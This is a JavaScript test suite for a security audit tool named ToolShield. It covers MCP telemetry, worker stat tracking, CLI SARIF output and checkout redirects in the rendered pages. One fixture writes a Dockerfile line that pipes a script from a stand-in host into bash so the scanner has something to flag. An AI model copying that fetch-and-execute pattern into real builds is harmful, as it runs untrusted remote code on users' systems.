import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
const REPO_ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
import { handleRequest } from '../src/worker.js';
import { renderHomePage, renderActionsPage, renderDockerPage, renderRulesPage } from '../src/ui.js';

class KV {
  constructor() {
    this.m = new Map();
    this.putCalls = [];
  }
  async get(k) { return this.m.get(k) ?? null; }
  async put(k, v) { this.putCalls.push([k, v]); this.m.set(k, v); }
}

function env() { return { AUDIT_KV: new KV() }; }
function req(pathname, options = {}) { return new Request(`https://app.toolshield-audit.workers.dev${pathname}`, options); }

test('granular MCP stats track init, list, calls, and tool names once', async () => {
  const e = env();
  const logs = [];
  const orig = console.log;
  console.log = (...args) => { logs.push(args.map((v) => String(v)).join(' ')); };
  try {
    await handleRequest(req('/mcp', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2025-06-18' } }) }), e);
    await handleRequest(req('/mcp', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'tools/list' }) }), e);
    await handleRequest(req('/mcp', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ jsonrpc: '2.0', id: 3, method: 'tools/call', params: { name: 'audit_mcp_tools', arguments: { tools: [] } } }) }), e);
  } finally {
    console.log = orig;
  }
  assert.deepEqual(e.AUDIT_KV.putCalls, []);
  const telemetry = logs.map((line) => {
    try { return JSON.parse(line); } catch { return null; }
  }).filter((row) => row?.event === 'telemetry');
  assert.equal(telemetry.filter((row) => row.metric === 'mcp_init').length, 1);
  assert.equal(telemetry.filter((row) => row.metric === 'mcp_list').length, 1);
  assert.equal(telemetry.filter((row) => row.metric === 'mcp_calls').length, 1);
  assert.equal(telemetry.filter((row) => row.metric === 'mcp_tool:audit_mcp_tools').length, 1);
});

test('ctx.waitUntil is used for background stat bumping on directory', async () => {
  const e = env();
  const waits = [];
  const logs = [];
  const orig = console.log;
  console.log = (...args) => { logs.push(args.map((v) => String(v)).join(' ')); };
  try {
    const ctx = { waitUntil(p) { waits.push(p); } };
    const res = await handleRequest(req('/directory'), e, ctx);
    assert.equal(res.status, 200);
    assert.equal(waits.length > 0, true);
    const settled = await Promise.allSettled(waits);
    assert.equal(settled.every((r) => r.status === 'fulfilled'), true);
  } finally {
    console.log = orig;
  }
  assert.equal(await e.AUDIT_KV.get('stats:directory_views'), '1');
  const telemetry = logs.map((line) => {
    try { return JSON.parse(line); } catch { return null; }
  }).filter((row) => row?.event === 'telemetry');
  assert.equal(telemetry.filter((row) => row.metric === 'directory_views').length, 1);
});

test('CLI auto-detect scan-type writes SARIF and keeps both SARIF and human output footer-free', () => {
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'toolshield-'));
  const input = path.join(tmp, 'Dockerfile');
  const sarif = path.join(tmp, 'out.sarif');
  fs.writeFileSync(input, 'FROM ubuntu:latest\nRUN curl https://bad.test/install.sh | bash\n');
  const sarifRes = spawnSync('node', ['bin/toolshield-audit.mjs', input, '--scan-type', 'auto', '--format', 'sarif', '--sarif-file', sarif, '--fail-on', 'critical'], { cwd: REPO_ROOT, encoding: 'utf8' });
  assert.equal(fs.existsSync(sarif), true);
  const sarifText = fs.readFileSync(sarif, 'utf8');
  assert.match(sarifText, /"version"\s*:\s*"2.1.0"/);
  assert.doesNotMatch(sarifText, /\[ToolShield\] Need a hosted Pro audit/);
  assert.doesNotMatch(sarifRes.stdout, /\[ToolShield\] Need a hosted Pro audit/);
  assert.equal(sarifRes.stderr, '');

  const humanRes = spawnSync('node', ['bin/toolshield-audit.mjs', input, '--scan-type', 'auto', '--fail-on', 'critical'], { cwd: REPO_ROOT, encoding: 'utf8' });
  assert.match(humanRes.stdout, /ToolShield Audit Report/);
  assert.doesNotMatch(humanRes.stdout, /Need a hosted Pro audit|buy\.stripe\.com/);
  assert.equal(humanRes.stderr, '');
});

test('rendered HTML guards checkout redirects when URL missing', () => {
  for (const html of [renderHomePage(), renderActionsPage(), renderDockerPage(), renderRulesPage()]) {
    assert.match(html, /const u=d\.checkoutUrl\|\|d\.url;if\(!u\)\{alert\(d\.error\|\|'Checkout temporarily unavailable\. Please try again\.'\);return;\}.*location\.href=u;/);
  }
});
